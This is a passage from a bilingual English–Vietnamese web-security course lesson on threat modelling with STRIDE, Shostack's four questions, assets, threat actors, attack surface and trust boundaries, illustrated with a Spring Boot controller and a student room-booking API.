        BookingDto updated = bookingService.approve(id);
        <span class="tok-comment">// [R] Repudiation defense: structured audit entry (never logs tokens/passwords)</span>
        auditLog.info("action=BOOKING_APPROVE actor={} targetId={}", lecturer.getUsername(), id);
        return updated;
    }
}</code></pre>
<p><em>Quick Java syntax &amp; Spring gotchas:</em> a Java <code>record</code> (since Java 16) declares an immutable data carrier in three lines — accepting <code>CreateBookingRequest</code> instead of your database entity blocks callers from sneaking <code>status</code> or <code>ownerId</code> into the JSON. <code>@Valid</code> enforces <code>@Pattern</code> and <code>@Min/@Max</code> before your method body runs, and <code>@AuthenticationPrincipal</code> injects the verified logged-in user from Spring Security. <strong>Watch out:</strong> <code>@PreAuthorize("hasRole('LECTURER')")</code> does nothing unless you annotate a Spring Security <code>@Configuration</code> class with <code>@EnableMethodSecurity</code>. Finally, remember to pair this controller with an ownership check on <code>GET /{id}</code> (<strong>[I]</strong>) and body-size/rate limits at the proxy or filter layer (<strong>[D]</strong>).</p>

<h3>How companies do this in practice</h3>
<p>In well-run engineering teams, threat modelling is <strong>not</strong> a bureaucratic two-week meeting — it is woven lightly into existing workflows:</p>
<ol>
  <li><strong>A 10-line "Security &amp; Threats" block inside every Design Doc / RFC:</strong> before building a new feature, the author lists the assets touched, any new trust boundary crossed, and 3–5 STRIDE bullets with mitigations.</li>
  <li><strong>Trigger list for mandatory Security Review:</strong> teams do not threat-model button color changes. They trigger a 20-minute review whenever a ticket touches <em>authentication/OAuth, roles/permissions, file uploads, payments/webhooks, outbound URL fetches, new external integrations, or sensitive personal data (PII)</em>.</li>
  <li><strong>Pull Request checklist:</strong> reviewers verify that new endpoints exist in the route auth matrix, accept an explicit field allowlist, enforce ownership checks, and include negative tests (asserting <code>401</code>/<code>403</code>/<code>400</code>).</li>
  <li><strong>Threats become Acceptance Criteria:</strong> instead of living in a forgotten wiki, each mitigation becomes a checkbox on the Jira/GitHub issue so QA and CI verify it automatically.</li>
</ol>
<p>If you want to go deeper into secure architecture after finishing this course, check out the optional companion courses <a href="/courses/threat-modeling">Threat Modeling &amp; Secure Design</a>, <a href="/courses/api-design">API &amp; System Design</a>, and <a href="/courses/software-architecture">Software Architecture</a>.</p>

<h3>What interviewers will ask</h3>
<ol>
  <li><strong>"Suppose we ask you to design a new 'Upload project report' or 'Password reset' feature. How would you threat-model it in 20 minutes?"</strong>
    <br><em>Short, crisp answer:</em> Follow Adam Shostack's four questions: spend 5 minutes sketching the data flow, assets, and trust boundaries; 8 minutes sweeping every boundary crossing with STRIDE (for upload: forged identity [S], active HTML/SVG <code>Content-Type</code> or foreign object key [T/E], missing upload audit log [R], leaking private files [I], huge file / storage exhaustion [D]); 5 minutes prioritizing controls; and 2 minutes turning each control into acceptance tests.</li>
  <li><strong>"Explain STRIDE and give one concrete web API example for each letter."</strong>
    <br><em>Short, crisp answer:</em> Name each letter, the security property it breaks, and one crisp backend example — <strong>S</strong>poofing (forged token / trusting <code>x-user-id</code>), <strong>T</strong>ampering (SQLi or mass-assigning <code>price: 0</code>), <strong>R</strong>epudiation (no audit log on approvals or deletes), <strong>I</strong>nformation Disclosure (IDOR reading another user's record or leaking stack traces), <strong>D</strong>enial of Service (no body-size cap or rate limit), and <strong>E</strong>levation of Privilege (student calling a lecturer-only route).</li>
  <li><strong>"What is a trust boundary, and why aren't HTTPS and a firewall enough to protect an API?"</strong>
    <br><em>Short, crisp answer:</em> A trust boundary separates zones with different trust levels — such as the public internet/browser and your backend API. HTTPS only encrypts traffic in transit and a firewall inspects network/HTTP patterns, neither of which knows whether logged-in user A owns booking <code>102</code> or is allowed to set <code>status: "approved"</code>. Therefore every request crossing into application code must still pass server-side authentication, authorization, and allowlist validation.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
<ol>
  <li><strong>Run all three demos locally:</strong> execute <code>node chay/sec-0-2-mo-hinh-de-doa/01-ban-do-be-mat-va-stride.mjs</code>, <code>node chay/sec-0-2-mo-hinh-de-doa/02-pha-va-va-tu-stride.mjs</code>, and <code>node --test --test-reporter=spec chay/sec-0-2-mo-hinh-de-doa/03-kiem-thu-stride.mjs</code>. Read the BEFORE vs. AFTER lines side by side.</li>
  <li><strong>Expand the Threat Model as Code:</strong> copy <code>01-ban-do-be-mat-va-stride.mjs</code> to a scratch copy and add a fourth entry point to <code>labFlowModel.entryPoints</code>: <code>POST /api/uploads/presign</code> (touching a new <code>lab_reports</code> asset, with <code>acceptsBody: true</code>, <code>sensitiveAction: true</code>, and <code>controls: ['signed_session']</code>). Add a custom STRIDE rule requiring <code>safe_content_type</code> on routes matching <code>/&#92;/uploads&#92;//</code>, run the script, and confirm the new finding appears before hardening and drops to <code>0</code> after hardening.</li>
  <li><strong>Break a test on purpose to prove it catches regressions:</strong> in a temporary copy of <code>02-pha-va-va-tu-stride.mjs</code>, comment out the <code>booking.ownerId !== actor.userId</code> check in Route 1, re-run <code>03-kiem-thu-stride.mjs</code>, and watch the <code>[I] Information Disclosure</code> test turn red — then restore the check and watch all 6 tests go green again.</li>
  <li><strong>Draft a 20-minute STRIDE table for your own project:</strong> pick one core feature of your course-long project (or your SWP391 project), list 3–4 assets, draw the trust boundary, and write one concrete threat + mitigation for each letter of STRIDE — you will bring this directly into <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3 (Project Milestone 0)</a>.</li>
</ol>
<p><strong>Done when:</strong> all 6 tests in <code>03-kiem-thu-stride.mjs</code> pass (<code>6/6 pass</code>), your modified <code>01-ban-do-be-mat-va-stride.mjs</code> detects and then clears the new upload-route threat (<code>0</code> unmitigated findings), and you have a 6-row STRIDE table saved for your own project ready for Lab 0.3.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Threat Modelling</span><span class="v">A structured design review (typically 15–20 minutes per feature) to spot and mitigate security flaws before writing code.</span></div>
  <div class="kv"><span class="k">Asset</span><span class="v">Any data, secret, state, compute budget, or service availability whose compromise harms users or the business.</span></div>
  <div class="kv"><span class="k">Threat Actor</span><span class="v">Any automated bot, dishonest user, careless insider, or targeted attacker capable of harming an asset.</span></div>
  <div class="kv"><span class="k">Attack Surface</span><span class="v">The complete set of entry and exit points (routes, headers, uploads, webhooks, ports, dependencies) reachable by untrusted input.</span></div>
  <div class="kv"><span class="k">Trust Boundary</span><span class="v">The dividing line where data crosses from a lower-trust zone (such as a browser) into a higher-trust zone (such as your API or database).</span></div>
  <div class="kv"><span class="k">Data Flow Diagram (DFD)</span><span class="v">A lightweight map of external entities, processes, data stores, data flows, and trust boundaries showing how requests move.</span></div>
  <div class="kv"><span class="k">STRIDE</span><span class="v">Six-category threat mnemonic: Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service, Elevation of Privilege.</span></div>
  <div class="kv"><span class="k">Mitigation &amp; Insecure Design</span><span class="v">A mitigation is a concrete control that reduces a threat; skipping design controls leads to OWASP A06:2025 Insecure Design.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li><strong>Threat modelling stops A06:2025 Insecure Design early:</strong> 20 minutes on the blueprint before coding catches missing design controls that automated scanners rarely detect.</li>
  <li><strong>Follow Adam Shostack's 4 questions:</strong> What are we building (Assets + DFD + Attack Surface + Trust Boundaries)? What can go wrong (STRIDE)? What will we do about it (Mitigate/Eliminate/Transfer/Accept)? Did we do well enough (automated tests + updates)?</li>
  <li><strong>Trust boundaries are where defenses live:</strong> HTTPS encrypts transit, not attacker intent — every arrow crossing from browser/internet into your API needs server-side auth, authorization, allowlist validation, rate limits, and audit logs.</li>
  <li><strong>STRIDE covers all six failure modes:</strong> Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service, and Elevation of Privilege — and maps directly to every upcoming chapter of this course.</li>
  <li><strong>Check feature interactions, not only isolated routes:</strong> real-world incidents (like Facebook's 2018 View As collision or student OAuth-merge and presigned-upload bugs) often emerge when two features cross a shared trust boundary.</li>
  <li><strong>Lock threats into code and tests:</strong> every high-priority row in your STRIDE table should produce a server-side control and a failing-then-passing regression test — next up, apply this workflow to your own project in <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3</a> and check your readiness in <a href="/courses/web-security/learn?lessonSlug=sec-0-4-quiz">Quiz 0.4</a>.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Threat_Modeling_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Threat Modeling Cheat Sheet</span><span class="lc-sub">Practical developer reference covering Shostack's four questions, DFD elements, trust boundaries, STRIDE, and threat response options.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-community/Threat_Modeling" target="_blank" rel="noopener">
  <span class="lc-ico">🗺️</span>
  <span class="lc-body"><span class="lc-title">OWASP Community — Threat Modeling Process</span><span class="lc-sub">Step-by-step guide to decomposing web applications, identifying entry points and assets, and categorizing threats with STRIDE.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-threat-dragon/" target="_blank" rel="noopener">
  <span class="lc-ico">🐉</span>
  <span class="lc-body"><span class="lc-title">OWASP Threat Dragon</span><span class="lc-sub">Free open-source threat-modelling app for drawing DFDs, marking trust boundaries, and tracking STRIDE mitigations right inside your Git repo.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-top-ten/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 (including A06:2025 Insecure Design)</span><span class="lc-sub">Official OWASP Top 10 portal explaining why threat modelling is the primary defense against insecure software design.</span></span>
</a>
<a class="link-card" href="/courses/threat-modeling">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Companion course: Threat Modeling &amp; Secure Design</span><span class="lc-sub">Optional deeper track on this site once you finish Web Security and want full-scale architecture threat modelling.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Mục 0 · Bài 0.2 · Bảo mật là kỹ năng của lập trình viên</span>
<h2>Dành 20 phút đi một vòng quanh bản vẽ trước khi đổ bê tông</h2>
<p class="lead">Ở <a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây (1/2)</a> và <a href="/courses/web-security/learn?lessonSlug=sec-0-9-bat-dau-khi-khong-co">Bắt đầu tại đây (2/2)</a>, bạn đã thấy những sai lầm rất đời thường biến thành sự cố lớn thế nào, và ở <a href="/courses/web-security/learn?lessonSlug=sec-0-1-phong-thi-nghiem">Bài 0.1</a> bạn đã dựng xong phòng thí nghiệm an toàn trên máy mình. Giờ là thói quen tạo nên khác biệt giữa người chỉ chạy theo vá lỗi sau khi ra mắt với kỹ sư chặn cả một nhóm lỗ hổng ngay từ lúc chưa gõ dòng code đầu tiên: <strong>mô hình hoá mối đe doạ (threat modelling)</strong> — quy trình rà soát thiết kế trong 20 phút gồm <strong>tài sản (assets)</strong>, <strong>kẻ tấn công (threat actors)</strong>, <strong>bề mặt tấn công (attack surface)</strong>, <strong>ranh giới tin cậy (trust boundaries)</strong> và <strong>STRIDE</strong>.</p>
<p>Mọi khái niệm trong bài đều được dạy từ con số 0. Học xong bài này, bạn không chỉ phác thảo được bảng mô hình hoá mối đe doạ cho một API đặt phòng thật (<strong>LabFlow</strong>) — bạn còn biến STRIDE thành mã Node.js chạy được ngay trên máy, tự tay phá thử cả 6 nhóm mối đe doạ, vá từng chỗ một và khoá chặt bằng test tự động. Kiến thức này dẫn thẳng vào <a href="/courses/web-security/learn?lessonSlug=sec-0-3-lab">Lab 0.3 (Mốc dự án 0)</a>, nơi bạn sẽ viết bản mô hình hoá 20 phút cho chính đề tài dự án xuyên suốt của mình.</p>

<h3>Mô hình hoá mối đe doạ là gì — đi một vòng quanh bản vẽ trước khi đổ bê tông</h3>
<p>Hãy tưởng tượng bạn sắp xây một căn nhà. Trước khi thợ đổ bê tông, bạn và kiến trúc sư cầm cây bút chì đi một vòng quanh bản vẽ mặt bằng rồi hỏi đúng bốn câu mộc mạc: <em>Két sắt và đồ quý sẽ để ở phòng nào? Ai có thể tìm cách đột nhập — kẻ trộm vãng lai thử từng cửa sổ quên khoá, hay người thợ cũ vẫn giữ chìa sơ cua? Căn nhà có bao nhiêu cửa chính, cửa sổ, ống thông gió trổ ra đường? Và ta cần lắp khoá, cảm biến hay xây tường chắn chỗ nào?</em> Dời một cánh cửa hay thêm ổ khoá trên giấy chỉ tốn 20 phút và một cục tẩy. Đục tường bê tông ra sửa sau ngày dọn vào ở tốn công sức và tiền bạc gấp chục lần.</p>
<p><strong>Mô hình hoá mối đe doạ (threat modelling)</strong> chính là buổi đi quanh bản vẽ trong 20 phút đó cho phần mềm. Thay vì đợi tới lúc kiểm thử xâm nhập (pentest), máy quét lỗ hổng hay kẻ tấn công tìm ra lỗi trên máy chủ thật (production), bạn dừng lại ngay trước khi code một tính năng (hoặc trước khi sửa đăng nhập, tải tệp, thanh toán, phân quyền) và hỏi một cách có hệ thống xem ai đó có thể lợi dụng thiết kế này như thế nào.</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-2-mo-hinh-de-doa-a1.webp" alt="Minh hoạ bản vẽ mặt bằng căn nhà có đường ranh giới bảo mật nét đứt bao quanh: các cánh cửa và cửa sổ phát sáng là điểm xâm nhập bị dò từ bên ngoài, trong khi kỹ sư cầm đèn pin bảo vệ két sắt và cơ sở dữ liệu bên trong."></p>
<p>Nhìn vào hình trên và nối thẳng từng chi tiết sang kỹ thuật phần mềm: chiếc két sắt và khối cơ sở dữ liệu bên trong là <strong>tài sản (assets)</strong> — những dữ liệu và chức năng quý giá bạn phải bảo vệ; những cánh cửa, cửa sổ và ống phụ phát sáng là <strong>bề mặt tấn công (attack surface)</strong> — mọi đường dẫn API, tiêu đề HTTP (header), ô tải tệp, webhook mà người ngoài chạm tới được; vòng rào nét đứt màu đỏ là <strong>ranh giới tin cậy (trust boundary)</strong> ngăn thế giới bên ngoài không đáng tin với phần lõi bên trong máy chủ; còn các bóng người và con bọ máy dò xét từ ngoài chính là <strong>kẻ tấn công (threat actors)</strong>.</p>
<p>Đây cũng là lý do OWASP đưa <strong>A06:2025 Insecure Design</strong> (Thiết kế không an toàn — trước là <strong>A04:2021</strong>) vào OWASP Top 10. Một <em>lỗi lập trình</em> (như quên viết truy vấn tham số hoá) có thể vá cục bộ trong một dòng code. Một <em>lỗi thiết kế</em> — chẳng hạn dựng luồng đặt lại mật khẩu, gộp tài khoản OAuth hay luồng tải tệp bằng URL ký sẵn (presigned URL) mà ngay từ đầu không hề thiết kế bước kiểm tra quyền sở hữu — nghĩa là chốt chặn bảo mật vốn chưa từng tồn tại. Các công cụ quét mã tự động rất hiếm khi phát hiện được chốt chặn bị thiếu trong thiết kế; còn 20 phút mô hình hoá mối đe doạ tóm gọn nó ngay khi sửa bản vẽ vẫn còn rất rẻ.</p>

<h4>Bốn câu hỏi kinh điển của Adam Shostack — xương sống của mô hình hoá thực dụng</h4>
<p>Tác giả và chuyên gia bảo mật <strong>Adam Shostack</strong> (trong cuốn sách kinh điển năm 2014 <em>Threat Modeling: Designing for Security</em>) rút gọn toàn bộ mô hình hoá mối đe doạ thành đúng bốn câu hỏi đơn giản mà lập trình viên nào cũng làm được trên bảng trắng hoặc một tệp Markdown — không cần bằng tiến sĩ bảo mật:</p>
<ol>
  <li><strong>Chúng ta đang xây cái gì? (What are we working on?)</strong> Phác nhanh các thành phần (trình duyệt, API, cơ sở dữ liệu, kho lưu trữ tệp, API bên thứ ba), liệt kê <em>tài sản</em>, đánh dấu <em>bề mặt tấn công</em> và kẻ đường <em>ranh giới tin cậy</em>.</li>
  <li><strong>Điều gì có thể sai hỏng? (What can go wrong?)</strong> Đi dọc từng mũi tên cắt qua ranh giới tin cậy bằng một danh sách kiểm — phổ biến nhất là <strong>STRIDE</strong> — để tìm các kịch bản bị lợi dụng có hệ thống thay vì đoán mò.</li>
  <li><strong>Chúng ta sẽ làm gì để xử lý nó? (What are we going to do about it?)</strong> Chọn biện pháp phòng thủ cụ thể (mitigations), xếp ưu tiên theo mức độ thiệt hại tới tài sản, rồi biến thành đầu việc (ticket) và bài test tự động.</li>
  <li><strong>Chúng ta đã làm đủ tốt chưa? (Did we do a good enough job?)</strong> Rà lại mô hình mỗi khi kiến trúc thay đổi, kiểm xem mỗi biện pháp đã có bài test chạy xanh chưa, và cập nhật mô hình sau mỗi lỗi hay sự cố thật.</li>
</ol>

<p>Khi bấm đồng hồ cho bốn câu hỏi đó, một buổi mô hình hoá thực dụng của lập trình viên gói gọn đẹp trong <strong>20 phút</strong> trước khi mở trình soạn code:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Phút 0–5 · Khoanh vùng</span><span class="lz-t">Vẽ luồng &amp; liệt kê tài sản</span><span class="lz-d">Vẽ sơ đồ luồng dữ liệu (DFD) 5 ô, gọi tên các tài sản quý nhất, liệt kê mọi route/đầu vào và kẻ đường ranh giới tin cậy.</span></div>
  <div class="lz-step"><span class="lz-k">Phút 5–13 · Soi lỗi</span><span class="lz-t">Quét lần lượt bằng STRIDE</span><span class="lz-d">Kiểm từng mũi tên đi qua ranh giới tin cậy theo đủ 6 chữ: Giả mạo, Can thiệp, Chối bỏ, Lộ thông tin, Từ chối dịch vụ, Leo quyền.</span></div>
  <div class="lz-step"><span class="lz-k">Phút 13–18 · Quyết định</span><span class="lz-t">Xếp ưu tiên &amp; chọn cách vá</span><span class="lz-d">Sắp xếp theo độ nhạy tài sản và khả năng xảy ra; chọn Giảm thiểu (Mitigate), Loại bỏ (Eliminate), Chuyển giao (Transfer) hay Chấp nhận (Accept).</span></div>
  <div class="lz-step"><span class="lz-k">Phút 18–20 · Khoá chặt</span><span class="lz-t">Viết ticket &amp; tiêu chí test</span><span class="lz-d">Đổi mỗi chốt chặn quan trọng thành tiêu chí chấp nhận cụ thể (ví dụ: "người không phải chủ gọi GET phải nhận 403") kèm test tự động.</span></div>
</div>

<h3>Tài sản, kẻ tấn công, bề mặt tấn công và ranh giới tin cậy</h3>
<p>Trước khi chạm vào STRIDE, bạn cần nắm chắc bốn viên gạch nền. Thiếu bốn khái niệm này, mô hình hoá rất dễ biến thành nỗi lo mơ hồ ("lỡ hacker tấn công server mình thì sao"). Nắm rõ chúng, mọi mối đe doạ đều trở nên cụ thể và kiểm chứng được bằng code.</p>

<h4>1. Tài sản (Assets) — bạn thật sự đang bảo vệ cái gì?</h4>
<p><strong>Tài sản (asset)</strong> là bất cứ thứ gì mà nếu bị mất, bị sửa trái phép, bị lộ hoặc bị gián đoạn đều gây hại cho người dùng, đội nhóm hoặc doanh nghiệp. Người mới thường nghĩ "tài sản = chỉ mỗi bảng <code>users</code> trong PostgreSQL". Trên thực tế, một dự án Node.js + Next.js + VPS điển hình phải bảo vệ ít nhất năm nhóm tài sản:</p>
<table>
  <thead>
    <tr><th>Nhóm tài sản</th><th>Ví dụ cụ thể trong LabFlow / đồ án web sinh viên</th><th>Hậu quả nếu bị xâm phạm</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Thông tin đăng nhập &amp; bí mật</strong></td><td>Chuỗi băm mật khẩu, khoá ký JWT/phiên đăng nhập, <code>DATABASE_URL</code>, khoá API Stripe/VNPay/R2</td><td>Chiếm toàn bộ tài khoản, xoá sạch cơ sở dữ liệu hoặc phát sinh hoá đơn cloud khổng lồ</td></tr>
    <tr><td><strong>Dữ liệu người dùng &amp; nghiệp vụ</strong></td><td>Email sinh viên, lịch đặt phòng, ghi chú riêng tư, tệp báo cáo PDF/video tải lên</td><td>Vi phạm quyền riêng tư, lộ dữ liệu cá nhân hoặc đồ án, mất niềm tin người dùng</td></tr>
    <tr><td><strong>Trạng thái &amp; tính đúng đắn nghiệp vụ</strong></td><td>Trạng thái duyệt phòng, số dư ví, tổng tiền đơn hàng, vai trò (role) tài khoản</td><td>Đặt phòng miễn phí, tự duyệt đơn giả, thanh toán 0 đồng hoặc sửa điểm trái phép</td></tr>
    <tr><td><strong>Tài nguyên máy &amp; ngân sách</strong></td><td>CPU/RAM của VPS, hạn mức gọi API trả phí bên thứ ba, dung lượng lưu trữ R2/S3</td><td>Web sập ngay giờ bảo vệ đồ án hoặc bị trừ tiền oan vào thẻ ngân hàng</td></tr>
    <tr><td><strong>Tính sẵn sàng &amp; uy tín</strong></td><td>Thời gian hoạt động của API, uy tín tên miền gửi email, kho tệp sạch không mã độc</td><td>Người dùng thật không vào được dịch vụ; trình duyệt cảnh báo tên miền nguy hiểm</td></tr>
  </tbody>
</table>

<h4>2. Kẻ tấn công (Threat Actors) — ai muốn đụng vào tài sản đó?</h4>
<p><strong>Kẻ tấn công (threat actor)</strong> là bất kỳ cá nhân hay hệ thống tự động nào có thể cố ý hoặc vô tình làm hại tài sản của bạn. Hãy bỏ ngay hình ảnh phim ảnh về một thiên tài mặc áo hoodie đen ngồi nhắm riêng vào bạn — trên mạng thật, web của bạn đối mặt với năm nhóm đối tượng rất cụ thể:</p>
<table>
  <thead>
    <tr><th>Nhóm kẻ tấn công</th><th>Động cơ &amp; trình độ</th><th>Hành vi điển hình nhắm vào ứng dụng web</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Bot quét tự động trên internet</strong></td><td>Kiếm lợi cơ hội (đào coin, trộm khoá API, gửi spam); chạy 24/7</td><td>Quét toàn bộ địa chỉ IPv4 công khai tìm <code>/.env</code>, <code>/.git</code>, trang quản trị hở và các CVE nổi tiếng; cào các commit GitHub công khai chỉ sau vài phút.</td></tr>
    <tr><td><strong>Người dùng thường tò mò hoặc gian lận</strong></td><td>Trình độ thấp–trung bình; muốn xài chùa, tăng quyền hoặc xem trộm dữ liệu người khác</td><td>Sửa <code>/bookings/101</code> thành <code>/bookings/102</code>, mở DevTools sửa JSON (<code>price: 0</code>, <code>role: "admin"</code>), hoặc lách giới hạn mã giảm giá/đặt phòng.</td></tr>
    <tr><td><strong>Kẻ cơ hội nhồi mật khẩu (credential stuffing)</strong></td><td>Lợi ích tài chính; dùng lại danh sách mật khẩu lộ và script khai thác có sẵn</td><td>Chạy công cụ thử hàng loạt mật khẩu vào <code>/login</code> không có giới hạn tần suất (rate limit), lợi dụng lỗi đặt lại mật khẩu/gộp OAuth, hoặc tải tệp HTML/SVG độc.</td></tr>
    <tr><td><strong>Người nội bộ sơ ý hoặc ác ý (insider)</strong></td><td>Đã có quyền vào repo, VPS hoặc admin; do bất cẩn hoặc lạm quyền</td><td>Lỡ đẩy <code>.env</code> lên Git, tắt kiểm tra chứng chỉ TLS để "hết báo lỗi", còn giữ quyền admin sau khi rời nhóm, hoặc sao chép dữ liệu người dùng.</td></tr>
    <tr><td><strong>Nhóm tấn công có chủ đích</strong></td><td>Trình độ cao, kiên nhẫn; nhắm vào tài sản tài chính, doanh nghiệp hoặc chuỗi cung ứng</td><td>Nối nhiều lỗi với nhau (ví dụ SSRF + quyền IAM quá rộng trên cloud, hoặc gói npm/Maven bị đầu độc) để đi sâu vào hạ tầng nội bộ.</td></tr>
  </tbody>
</table>
<p>Hãy để ý một bước chuyển tư duy rất quan trọng: <strong>một tài khoản sinh viên đã đăng nhập hợp lệ vẫn là kẻ tấn công tiềm năng</strong> ngay giây phút người đó thử làm việc vượt quyền (đọc đơn đặt phòng của bạn cùng lớp hoặc tự duyệt đơn của mình). Xác thực (Authentication) chỉ cho biết <em>ai</em> đang gõ cửa; nó không bao giờ có nghĩa là bạn được tin mọi thứ họ yêu cầu.</p>

<h4>3. Bề mặt tấn công (Attack Surface) — mọi cánh cửa, cửa sổ và ống gió của ứng dụng</h4>
<p><strong>Bề mặt tấn công (attack surface)</strong> là toàn bộ tập hợp những điểm mà tác nhân không đáng tin có thể đưa dữ liệu vào hệ thống hoặc lấy dữ liệu ra. Cứ thêm một route mới, một tham số query, một nút tải tệp hay một webhook là bạn vừa mở thêm một cánh cửa. Khi lập bản đồ cho ứng dụng Node.js + Next.js hoặc Spring Boot, đừng chỉ đếm form HTML — hãy kiểm đủ bảy mặt:</p>
<ul>
  <li><strong>Đường dẫn HTTP &amp; tham số:</strong> các endpoint REST/GraphQL, tham số trên URL (<code>:id</code>), chuỗi truy vấn (query string), nội dung JSON/form gửi lên.</li>
  <li><strong>Tiêu đề HTTP (headers) &amp; cookie:</strong> <code>Authorization</code>, <code>Cookie</code>, <code>Origin</code>, <code>Host</code>, <code>X-Forwarded-For</code>, header nội bộ như <code>X-Internal-Token</code> — <em>mọi header đều có thể bị phía gọi tự tạo giả</em>.</li>
  <li><strong>Tải tệp lên &amp; lấy dữ liệu từ URL ngoài:</strong> ảnh đại diện, thông tin mô tả tải lên URL ký sẵn R2/S3 (<code>Content-Type</code>, object key), tính năng "nhập từ URL" hay chuyển HTML sang PDF/ảnh.</li>
  <li><strong>Kênh thời gian thực &amp; bất đồng bộ:</strong> sự kiện WebSocket / Socket.IO, webhook thanh toán (VNPay/MoMo/Stripe), dữ liệu từ hàng đợi tin nhắn (message queue).</li>
  <li><strong>Mã gửi xuống trình duyệt &amp; bộ nhớ trình duyệt:</strong> biến <code>NEXT_PUBLIC_*</code> của Next.js, tệp JavaScript public, <code>localStorage</code> và các điểm chèn DOM.</li>
  <li><strong>Hạ tầng &amp; giao diện quản trị:</strong> cấu hình Nginx, các cổng đang mở trên VPS (SSH, PostgreSQL 5432, Redis 6379), Docker daemon, nhật ký CI/CD.</li>
  <li><strong>Chuỗi cung ứng (supply chain):</strong> thư viện <code>npm</code> / Maven trực tiếp và bắc cầu, image nền Docker và quy trình GitHub Actions.</li>
</ul>
<p><strong>Nguyên tắc vàng thu hẹp bề mặt tấn công:</strong> endpoint an toàn nhất là endpoint bạn xoá bỏ hoặc không bao giờ phơi ra ngoài. Đừng để sót các đường dẫn gỡ lỗi (<code>/api/debug</code>, <code>/swagger</code> cho phép ghi trên production), trang admin không dùng, hay cổng cơ sở dữ liệu mở thẳng ra internet.</p>

<h4>4. Ranh giới tin cậy (Trust Boundaries) &amp; Sơ đồ luồng dữ liệu mini (DFD)</h4>
<p><strong>Sơ đồ luồng dữ liệu (DFD — Data Flow Diagram)</strong> chỉ dùng đúng bốn khối đơn giản để vẽ đường đi của dữ liệu: <strong>Tác nhân ngoài (External Entities)</strong> như người dùng hay cổng thanh toán, <strong>Tiến trình xử lý (Processes)</strong> như frontend Next.js, backend Express/Spring hay tiến trình chạy nền (cron), <strong>Kho dữ liệu (Data Stores)</strong> như PostgreSQL, Redis, bucket R2/S3, và <strong>Luồng dữ liệu (Data Flows)</strong> là các mũi tên mang HTTP request, câu lệnh SQL hoặc tệp.</p>
<p><strong>Ranh giới tin cậy (trust boundary)</strong> là đường ranh vô hình nơi dữ liệu đi từ vùng có mức tin cậy <em>thấp hơn</em> sang vùng có mức tin cậy <em>cao hơn</em> — ví dụ từ trình duyệt của người dùng ngoài internet vào Express API của bạn, từ webhook bên thứ ba vào backend, hoặc từ API vào PostgreSQL. <strong>Mọi mũi tên cắt qua ranh giới tin cậy đều bắt buộc phải có kiểm tra hợp lệ, xác thực, phân quyền hoặc mã hoá an toàn.</strong> Hãy nhìn chồng tầng ranh giới tin cậy của một hệ thống web thật (Node.js + Next.js + VPS):</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Vùng 0 · Không tin cậy</span><span class="lz-v"><strong>Trình duyệt, app di động, curl, bot internet, webhook bên ngoài</strong> — kẻ tấn công kiểm soát từng byte của URL, header, cookie và body.</span></div>
  <div class="lz-layer"><span class="lz-k">Ranh giới 1 · Lớp biên</span><span class="lz-v"><strong>Nginx / reverse proxy / Cloudflare</strong> — chấm dứt mã hoá TLS, giới hạn kích thước body và tần suất thô, xoá header <code>X-Forwarded-For</code> giả. <em>KHÔNG biết luật nghiệp vụ hay ai là chủ bản ghi.</em></span></div>
  <div class="lz-layer"><span class="lz-k">Vùng 1 · Máy chủ ứng dụng</span><span class="lz-v"><strong>Express / Next.js Route Handlers / Spring Boot API</strong> — phải xác thực phiên/JWT đã ký, kiểm vai trò &amp; chủ sở hữu bản ghi, lọc danh sách trắng trường JSON và ghi log kiểm toán.</span></div>
  <div class="lz-layer"><span class="lz-k">Ranh giới 2 · Dữ liệu &amp; gọi ra</span><span class="lz-v"><strong>API → PostgreSQL / Redis / R2 / URL bên ngoài</strong> — chỉ dùng truy vấn tham số hoá (Ch 1), hạ kiểu tệp nguy hiểm &amp; kiểm chủ key upload (Ch 6), danh sách trắng chống SSRF khi gọi ra ngoài (Ch 6).</span></div>
  <div class="lz-layer"><span class="lz-k">Vùng 2 · Tài sản lõi</span><span class="lz-v"><strong>PostgreSQL, Redis, bucket R2/S3, bí mật trong biến môi trường</strong> — chỉ lắng nghe trên mạng nội bộ/localhost (không mở <code>0.0.0.0</code> ra ngoài), tài khoản CSDL quyền tối thiểu (Ch 1 &amp; Ch 7).</span></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — "Web mình bật HTTPS và đặt Nginx/Cloudflare phía trước rồi, nên request đi tới controller Express hay Spring là đã an toàn."</strong> HTTPS chỉ mã hoá đường ống giữa trình duyệt với máy chủ để người ngồi cùng quán cà phê Wi-Fi không nghe lén hay sửa gói tin trên đường truyền. Nó <em>không hề</em> ngăn chính người gọi tự gửi JSON giả mạo (<code>hours: -5</code>, <code>role: "admin"</code>), header tự chế, chuỗi SQL injection hay mã đơn đặt phòng của người khác đi qua đúng đường ống HTTPS đó. Ranh giới 1 (TLS/proxy) và Ranh giới 2 (mã ứng dụng của bạn) giải quyết hai việc hoàn toàn khác nhau — đừng bao giờ bỏ qua bước kiểm tra hợp lệ và phân quyền chỉ vì lưu lượng đi qua HTTPS.</p></div>

<h3>STRIDE nhập môn: sáu kiểu kẻ xấu phá thiết kế của bạn</h3>
